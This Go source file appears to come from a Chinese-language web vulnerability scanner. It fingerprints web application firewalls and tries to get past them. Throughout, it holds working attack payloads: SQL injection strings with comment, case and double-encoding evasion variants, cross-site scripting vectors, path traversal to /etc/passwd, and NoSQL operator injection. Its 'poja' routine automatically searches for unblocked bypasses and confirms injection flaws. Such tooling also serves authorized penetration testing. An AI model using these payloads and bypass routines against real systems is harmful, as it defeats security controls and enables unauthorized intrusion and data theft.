package main

import (
	"context"
	"fmt"
	"net/http"
	"sort"
	"strconv"
	"strings"
	"time"
)

type wafFingerprint struct {
	Detected       bool     `json:"detected"`
	Name           string   `json:"name"`
	Confidence     string   `json:"confidence"`
	Evidence       []string `json:"evidence"`
	Blocked        bool     `json:"blocked"`
	BaselineStatus int      `json:"baseline_status"`
	AttackStatus   int      `json:"attack_status"`
	Server         string   `json:"server,omitempty"`
	Headers        []string `json:"headers,omitempty"`
}

func responseHeaderText(r *httpResult) string {
	if r == nil || r.Headers == nil {
		return ""
	}
	keys := make([]string, 0, len(r.Headers))
	for k := range r.Headers {
		keys = append(keys, k)
	}
	sortStrings(keys)
	var b strings.Builder
	for _, k := range keys {
		b.WriteString(k)
		b.WriteString(": ")
		b.WriteString(strings.Join(r.Headers[k], ", "))
		b.WriteString("\n")
	}
	return b.String()
}

func responseWAFMatch(r *httpResult) (string, string) {
	if r == nil {
		return "", ""
	}
	compiled := cachedCompiled("waf_sigs", func() []namedRegex { return compiledNamed(wafSignatures) })
	hay := responseHeaderText(r)
	if len(r.Text) > 64<<10 {
		hay += "\n" + r.Text[:64<<10]
	} else {
		hay += "\n" + r.Text
	}
	if label, ok := matchNamed(compiled, hay); ok {
		return label, "响应特征命中 WAF 指纹: " + label
	}
	return "", ""
}

func responseWAFBlocked(r *httpResult) (bool, string) {
	if r == nil || r.Err != nil {
		return false, ""
	}
	low := strings.ToLower(r.Text)
	for _, p := range wafBlockPatterns {
		if strings.Contains(low, strings.ToLower(p)) {
			if r.Status == http.StatusForbidden || r.Status == http.StatusNotAcceptable || r.Status == http.StatusTooManyRequests ||
				r.Status == http.StatusServiceUnavailable || r.Status == http.StatusBadRequest || r.Status >= 500 ||
				strings.Contains(low, "blocked") || strings.Contains(low, "waf") || strings.Contains(low, "防火墙") || strings.Contains(low, "拦截") {
				return true, fmt.Sprintf("状态 %d 且响应命中拦截特征 %q", r.Status, p)
			}
		}
	}
	if r.Status == http.StatusTooManyRequests || r.Status == http.StatusNotAcceptable {
		return true, fmt.Sprintf("状态 %d（限流/不可接受，疑似 WAF 拦截）", r.Status)
	}
	return false, ""
}

func fingerprintWAF(ctx context.Context, s *httpSession, rawURL, param string, post bool, data map[string]any) wafFingerprint {
	fp := wafFingerprint{Evidence: []string{}}
	base := sendProbe(ctx, s, rawURL, param, "1", post, data)
	if base != nil {
		fp.BaselineStatus = base.Status
		fp.Server = sanitizePreview(base.header("Server"), 100)
	}
	attackPayload := "1' OR '1'='1' -- -<script>alert(1)</script>"
	attack := sendProbe(ctx, s, rawURL, param, attackPayload, post, data)
	if attack != nil {
		fp.AttackStatus = attack.Status
	}
	for _, r := range []*httpResult{base, attack} {
		if name, evidence := responseWAFMatch(r); name != "" && fp.Name == "" {
			fp.Detected = true
			fp.Name = name
			fp.Confidence = "medium"
			fp.Evidence = append(fp.Evidence, evidence)
		}
	}
	if base != nil && base.Headers != nil {
		for _, h := range []string{"Server", "CF-Ray", "X-Sucuri-ID", "X-CDN", "X-WAF", "X-Powered-By", "Via"} {
			if v := base.header(h); v != "" {
				fp.Headers = append(fp.Headers, h+": "+sanitizePreview(v, 100))
			}
		}
	}
	if blocked, evidence := responseWAFBlocked(attack); blocked {
		fp.Blocked = true
		fp.Evidence = append(fp.Evidence, evidence)
		if fp.Name == "" {
			fp.Name = "Generic WAF"
			fp.Detected = true
		} else {
			fp.Confidence = "high"
		}
	}
	if base != nil && attack != nil && attack.Status != base.Status {
		if fp.Name != "" {
			fp.Evidence = append(fp.Evidence, fmt.Sprintf("攻击探测触发状态变化: %d -> %d", base.Status, attack.Status))
		}
	}
	if fp.Name == "" {
		fp.Name = "unknown"
	}
	return fp
}

func wafFamilyPayloads(family string, limit int) []string {
	base := append([]string{}, wafBypassPayloads[family]...)
	switch family {
	case "sqli":
		base = append(base, seedRaws("sqli", "", "error", "boolean", "time", "union")...)
	case "xss":
		base = append(base, xssPolyglots...)
	case "lfi":
		base = append(base, lfiTraversalPayloads...)
		base = append(base, lfiEncodingPayloads...)
	case "ssti":
		base = append(base, sstiPayloads...)
	case "nosqli":
		base = append(base, nosqliErrorPayloads...)
		base = append(base, nosqliBoolTruePayloads...)
	}
	base = dedupeStrings(base)
	if limit > 0 && len(base) > limit {
		base = base[:limit]
	}
	return base
}

func wafRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "q")
	fp := fingerprintWAF(ctx, s, rawURL, param, false, nil)
	res := newResult("waf", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["waf"] = fp
	res["waf_name"] = fp.Name
	res["detected"] = fp.Detected
	res["blocked"] = fp.Blocked
	res["bypass_payloads"] = map[string][]string{}
	res["bypasses"] = []map[string]any{}
	for _, fam := range []string{"sqli", "xss", "lfi", "ssti", "nosqli"} {
		ps := wafFamilyPayloads(fam, 4)
		res["bypass_payloads"].(map[string][]string)[fam] = ps
		if fp.Blocked {
			for _, p := range ps {
				if ctx.Err() != nil {
					break
				}
				r := sendProbe(ctx, s, rawURL, param, p, false, nil)
				blocked, _ := responseWAFBlocked(r)
				if respOK(r) && !blocked && r.Status != fp.AttackStatus && r.Status < 400 {
					res["bypasses"] = append(res["bypasses"].([]map[string]any), map[string]any{
						"family": fam, "payload": p, "status": r.Status, "preview": respPreview(r, 100),
					})
					if len(res["bypasses"].([]map[string]any)) >= 8 {
						break
					}
				}
			}
		}
	}
	if len(res["bypasses"].([]map[string]any)) > 0 {
		first := res["bypasses"].([]map[string]any)[0]
		addFinding(res, findingSpec{
			Type: "waf_bypass", Severity: "medium", Title: "WAF 绕过载荷可能生效",
			URL: rawURL, Param: param, Payload: fmt.Sprint(first["payload"]),
			Evidence:        fmt.Sprintf("%v 载荷未被拦截，状态 %v", first["family"], first["status"]),
			ConfidenceScore: 0.55,
		})
	}
	if len(fp.Evidence) > 0 {
		res["evidence"] = fp.Evidence
	}
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func wafHeavyVariants() []string {
	var out []string
	for _, fam := range []string{"sqli", "xss", "lfi", "ssti", "nosqli"} {
		out = append(out, wafBypassPayloads[fam]...)
	}
	out = append(out,
		"1'/**/OR/**/1=1-- -",
		"1'/*!50000OR*/1=1-- -",
		"1'%20oR%201=1--%20",
		"1'%0aOR%0a1=1--",
		"1'%2520OR%25201%253D1--",
		"1%27%2520OR%25201%253D1--",
		"1' UnIoN SeLeCt NULL-- -",
		"1' AND 1=CONVERT(int,@@version)-- -",
		"%ef%bc%871%ef%bc%87%20OR%201=1--",
		"<svg/onload=alert(1)>",
		"<ScRiPt>alert(1)</sCrIpT>",
		"<img/src=x/onerror=alert(1)>",
		"<scr<script>ipt>alert(1)</scr</script>ipt>",
		"&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;",
	)
	return dedupeStrings(out)
}

func wafHeavyRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	post := args.boolv("post")
	data := postDataMap(args)
	fp := fingerprintWAF(ctx, s, rawURL, param, post, data)
	res := newResult("waf-heavy", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["waf"] = fp
	res["waf_name"] = fp.Name
	res["detected"] = fp.Detected
	res["blocked"] = fp.Blocked
	res["tests"] = []map[string]any{}
	res["bypasses"] = []map[string]any{}
	variants := wafHeavyVariants()
	if len(variants) > 28 {
		variants = variants[:28]
	}
	baseBlocked := fp.Blocked
	for _, payload := range variants {
		if ctx.Err() != nil {
			break
		}
		r := sendProbe(ctx, s, rawURL, param, payload, post, data)
		if !respOK(r) {
			continue
		}
		blocked, _ := responseWAFBlocked(r)
		rname, _ := responseWAFMatch(r)
		pass := !blocked && (rname == "" || r.Status < 400)
		entry := map[string]any{
			"payload": sanitizePreview(payload, 160), "status": r.Status,
			"blocked": blocked, "waf_header": rname != "", "pass": pass,
		}
		res["tests"] = append(res["tests"].([]map[string]any), entry)
		if baseBlocked && pass && r.Status < 400 && !similarResponse(fpBaselineResp(ctx, s, rawURL, param, post, data), r) {
			res["bypasses"] = append(res["bypasses"].([]map[string]any), entry)
			if len(res["bypasses"].([]map[string]any)) >= 6 {
				break
			}
		}
	}
	if len(res["bypasses"].([]map[string]any)) > 0 {
		b := res["bypasses"].([]map[string]any)[0]
		addFinding(res, findingSpec{
			Type: "waf_bypass", Severity: "high", Title: "WAF 严格绕过检测：存在未被拦截的变体",
			URL: rawURL, Param: param, Payload: fmt.Sprint(b["payload"]),
			Evidence:        fmt.Sprintf("WAF 拦截原始攻击载荷，但绕过变体返回 %v 且未命中拦截特征", b["status"]),
			ConfidenceScore: 0.66,
		})
	}
	res["attempts"] = len(res["tests"].([]map[string]any))
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func fpBaselineResp(ctx context.Context, s *httpSession, rawURL, param string, post bool, data map[string]any) *httpResult {
	return sendProbe(ctx, s, rawURL, param, "1", post, data)
}

func sqliBypassVariants(payload string) map[string]string {
	out := map[string]string{}
	out["raw"] = payload
	out["url"] = strings.ReplaceAll(strings.ReplaceAll(payload, " ", "%20"), "'", "%27")
	out["double_url"] = strings.ReplaceAll(strings.ReplaceAll(out["url"], "%", "%25"), "%25", "%25")
	out["lower"] = strings.ToLower(payload)
	out["upper_keywords"] = strings.NewReplacer(" or ", " OR ", " union ", " UNION ", " select ", " SELECT ", " and ", " AND ").Replace(strings.ToLower(payload))
	out["comment"] = strings.ReplaceAll(strings.ReplaceAll(payload, " OR ", "/**/OR/**/"), " ", "/**/")
	out["newline"] = strings.ReplaceAll(strings.ReplaceAll(payload, " ", "%0a"), "'", "%27%0a")
	out["inline_comment"] = strings.ReplaceAll(payload, "OR", "/*!50000OR*/")
	out["tab"] = strings.ReplaceAll(payload, " ", "\t")
	out["gzip_equivalent"] = strings.ReplaceAll(payload, " ", "%09%0d%0a")
	return out
}

func pojaVulnSignal(ctx context.Context, s *httpSession, rawURL, param, vulnType string, base *httpResult, payload string, post bool, data map[string]any) (bool, string) {
	switch vulnType {
	case "sqli":
		r := sendProbe(ctx, s, rawURL, param, payload, post, data)
		if respOK(r) {
			cleaned := strings.ReplaceAll(r.Text, payload, "")
			if pat, ok := sqlErrorMatch(cleaned); ok && !sqlErrInBase(base, pat) {
				return true, "SQL 报错特征: " + pat
			}
		}
		t := payload + "' AND '1'='1"
		f := payload + "' AND '1'='2"
		rt := sendProbe(ctx, s, rawURL, param, t, post, data)
		rf := sendProbe(ctx, s, rawURL, param, f, post, data)
		if respOK(rt) && respOK(rf) && respOK(base) {
			if similarResponse(base, rt) && !similarResponse(base, rf) &&
				(absInt(len(rt.Body)-len(rf.Body)) > 30 || rt.Status != rf.Status || bodySimilarity(rt.Text, rf.Text) < 0.95) {
				return true, fmt.Sprintf("布尔盲注差分: true=%d/%d, false=%d/%d", rt.Status, len(rt.Body), rf.Status, len(rf.Body))
			}
		}
	case "ssti":
		a, b := 31, 47
		product := strconv.Itoa(a * b)
		for _, tpl := range sstiTemplates(a, b) {
			r := sendProbe(ctx, s, rawURL, param, tpl.Payload, post, data)
			if respOK(r) && strings.Contains(r.Text, product) && !strings.Contains(respBody(base), product) {
				return true, "模板求值回显 " + product + "（" + tpl.Engine + "）"
			}
		}
	case "xss":
		for _, p := range []string{`<script>alert("poja")</script>`, `"><svg/onload=alert("poja")>`} {
			r := sendProbe(ctx, s, rawURL, param, p, post, data)
			if respOK(r) && strings.Contains(r.Text, p) && !containsAnyFold(r.Text, "&lt;script", "&quot;&gt;&lt;svg") {
				return true, "未转义反射载荷"
			}
		}
	case "lfi":
		for _, p := range []string{"../../../../etc/passwd", "....//....//....//etc/passwd", "..%2f..%2f..%2f..%2fetc%2fpasswd"} {
			r := sendProbe(ctx, s, rawURL, param, p, post, data)
			if respOK(r) {
				cleaned := strings.ReplaceAll(r.Text, p, "")
				if pat, ok := matchList(lfiEvidencePatternsStrings(), cleaned); ok && !containsAnyFold(respBody(base), pat) {
					return true, "LFI 证据: " + pat
				}
			}
		}
	case "nosqli":
		for _, p := range []string{`{"$ne": ""}`, `' || '1'=='1`, `[$ne]=`} {
			r := sendProbe(ctx, s, rawURL, param, p, post, data)
			if respOK(r) {
				cleaned := strings.ReplaceAll(r.Text, p, "")
				if pat, ok := matchList(nosqliErrorPatterns, cleaned); ok && !containsAnyFold(respBody(base), pat) {
					return true, "NoSQL 错误特征: " + pat
				}
			}
		}
	}
	return false, ""
}

func lfiEvidencePatternsStrings() []string {
	out := make([]string, 0, len(lfiEvidencePatterns))
	for _, p := range lfiEvidencePatterns {
		out = append(out, p.Re)
	}
	return out
}

func sqlErrInBase(base *httpResult, pat string) bool {
	if base == nil {
		return false
	}
	_, ok := sqlErrorMatch(base.Text)
	return ok && strings.Contains(strings.ToLower(base.Text), strings.ToLower(pat))
}

func pojaRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	vulnType := args.str("vuln_type", "sqli")
	if vulnType == "" {
		vulnType = "sqli"
	}
	post := args.boolv("post")
	data := postDataMap(args)
	base := sendProbe(ctx, s, rawURL, param, "1", post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	fp := fingerprintWAF(ctx, s, rawURL, param, post, data)
	wafName := strings.TrimSpace(args.str("waf", ""))
	if wafName == "" {
		wafName = fp.Name
	}
	payload := args.str("payload", "1' OR 1=1 -- -")
	adaptive := true
	if args.has("adaptive") {
		adaptive = args.boolv("adaptive")
	}
	testSQLi := true
	if args.has("test_sqli") {
		testSQLi = args.boolv("test_sqli")
	}
	res := newResult("poja", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["waf"] = fp
	res["waf_name"] = wafName
	res["payload"] = payload
	res["vuln_type"] = vulnType
	res["bypass_payloads"] = wafFamilyPayloads(vulnType, 20)
	res["encoded_variants"] = []map[string]any{}
	res["bypasses"] = []map[string]any{}
	res["vulnerable"] = false
	res["best_payload"] = ""
	attack := sendProbe(ctx, s, rawURL, param, payload, post, data)
	baseBlocked, _ := responseWAFBlocked(attack)
	res["blocked"] = baseBlocked
	tried := 0
	if adaptive {
		variants := sqliBypassVariants(payload)
		keys := make([]string, 0, len(variants))
		for k := range variants {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		adaptiveRes := map[string]any{"success": false, "attempts": 0}
		for _, k := range keys {
			if ctx.Err() != nil {
				break
			}
			v := variants[k]
			tried++
			r := sendProbe(ctx, s, rawURL, param, v, post, data)
			blocked, _ := responseWAFBlocked(r)
			signal, evidence := pojaVulnSignal(ctx, s, rawURL, param, vulnType, base, v, post, data)
			passed := respOK(r) && !blocked && r.Status < 400
			entry := map[string]any{"name": k, "payload": sanitizePreview(v, 160), "status": statusOf(r), "blocked": blocked, "passed": passed, "signal": signal}
			res["encoded_variants"] = append(res["encoded_variants"].([]map[string]any), entry)
			if passed && (baseBlocked || fp.Detected) {
				res["bypasses"] = append(res["bypasses"].([]map[string]any), map[string]any{"name": k, "payload": v, "status": statusOf(r)})
			}
			if signal {
				adaptiveRes = map[string]any{"success": true, "attempts": tried, "payload": v, "name": k, "evidence": evidence}
				res["vulnerable"] = true
				res["best_payload"] = v
				addFinding(res, findingSpec{
					Type: "poja", Severity: "high", Title: "破甲流程确认漏洞（" + vulnType + "）",
					URL: rawURL, Param: param, Payload: v, Evidence: evidence,
					ConfidenceScore: 0.8,
					Details:         map[string]any{"variant": k, "waf": wafName},
				})
				break
			}
		}
		adaptiveRes["attempts"] = tried
		res["adaptive"] = adaptiveRes
		if res["best_payload"] == "" && len(res["bypasses"].([]map[string]any)) > 0 {
			res["best_payload"] = res["bypasses"].([]map[string]any)[0]["payload"]
		}
	}
	if testSQLi && !res["vulnerable"].(bool) && vulnType == "sqli" {
		sqliRes := map[string]any{"vulnerable": false, "bypasses": []map[string]any{}, "best_payload": ""}
		candidates := append([]string{payload}, wafFamilyPayloads("sqli", 10)...)
		for _, cand := range candidates {
			if ctx.Err() != nil {
				break
			}
			tried++
			r := sendProbe(ctx, s, rawURL, param, cand, post, data)
			blocked, _ := responseWAFBlocked(r)
			signal, evidence := pojaVulnSignal(ctx, s, rawURL, param, "sqli", base, cand, post, data)
			if signal {
				sqliRes["vulnerable"] = true
				sqliRes["best_payload"] = cand
				sqliRes["evidence"] = evidence
				res["vulnerable"] = true
				res["best_payload"] = cand
				addFinding(res, findingSpec{
					Type: "poja", Severity: "high", Title: "破甲流程确认 SQL 注入",
					URL: rawURL, Param: param, Payload: cand, Evidence: evidence,
					ConfidenceScore: 0.82,
					Details:         map[string]any{"waf": wafName},
				})
				break
			}
			if baseBlocked && !blocked && respOK(r) && r.Status < 400 {
				sqliRes["bypasses"] = append(sqliRes["bypasses"].([]map[string]any), map[string]any{"payload": cand, "status": r.Status})
				if sqliRes["best_payload"] == "" {
					sqliRes["best_payload"] = cand
				}
			}
		}
		res["sqli_test"] = sqliRes
		if res["best_payload"] == "" && sqliRes["best_payload"] != "" {
			res["best_payload"] = sqliRes["best_payload"]
		}
	}
	res["attempts"] = tried
	if res["vulnerable"].(bool) {
		res["confidence"] = confLevel(res["confidence_score"].(float64))
	} else {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func wafTools() []toolDef {
	return []toolDef{
		netTool("waf", "WAF 指纹识别与绕过载荷探测（30+ 指纹库）", []argSpec{
			urlArg(),
			optStr("param", "探测参数名（默认 q）"),
		}, wafRun),
		netTool("waf-heavy", "WAF 严格绕过注入检测（HPP/大小写/注释嵌套/双重编码/Unicode）", injectArgs("id"), wafHeavyRun),
		netTool("poja", "破甲一键流程（WAF 指纹 + 自适应编码绕过 + 漏洞信号验证）", injectArgs("id",
			optStr("payload", "基准攻击载荷（默认 1' OR 1=1 -- -）"),
			optStr("waf", "显式指定 WAF 名称（默认自动指纹）"),
			enumArg("vuln_type", "漏洞类型", false, "sqli", "xss", "lfi", "ssti", "nosqli"),
			optBool("adaptive", "启用自适应编码链穿透（默认 true）"),
			optBool("test_sqli", "启用 SQL 注入定向验证（默认 true）"),
		), pojaRun),
	}
}

var _ = time.Second
